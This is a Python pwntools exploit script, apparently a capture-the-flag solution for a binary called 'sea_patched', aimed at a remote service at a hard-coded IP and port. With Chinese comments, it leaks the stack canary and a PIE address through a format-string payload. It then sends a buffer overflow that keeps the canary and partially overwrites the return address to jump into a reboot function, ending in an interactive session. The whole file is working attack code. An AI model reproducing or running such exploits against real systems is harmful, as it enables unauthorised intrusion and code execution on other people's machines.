from pwn import *


HOST = "39.96.193.120"
PORT = 10009

context.binary = ELF("./sea_patched", checksec=False)
context.log_level = "info"


def start():
    if args.LOCAL:
        return process(["./sea_patched"])
    return remote(HOST, PORT)


def main():
    io = start()
    dollar = bytes([0x24])

    io.recvuntil(b"> ")

    # 第一次机会：格式化字符串泄露 canary 和 PIE 内返回地址。
    # 不能直接在 shell 里写 $，这里用 bytes([0x24]) 规避环境变量展开问题。
    leak_payload = b"%21" + dollar + b"p.%23" + dollar + b"p\x00"
    io.send(leak_payload)

    leak = io.recvuntil(b"> ")
    leak_line = leak.split(b"[Remaining")[0].strip()
    canary_s, ret_s = leak_line.split(b".")[:2]

    canary = int(canary_s, 16)
    main_ret = int(ret_s, 16)
    pie_base = main_ret - 0x13FB
    target = pie_base + 0x122E

    log.success(f"canary   = {canary:#x}")
    log.success(f"main_ret = {main_ret:#x}")
    log.success(f"pie_base = {pie_base:#x}")
    log.success(f"target   = {target:#x}")

    # 第二次机会：覆盖返回地址低 2 字节，跳到 system_reboot_comms+5。
    payload = b"A" * 0x68
    payload += p64(canary)
    payload += b"B" * 8
    payload += p16(target & 0xFFFF)

    io.send(payload)
    io.interactive()


if __name__ == "__main__":
    main()
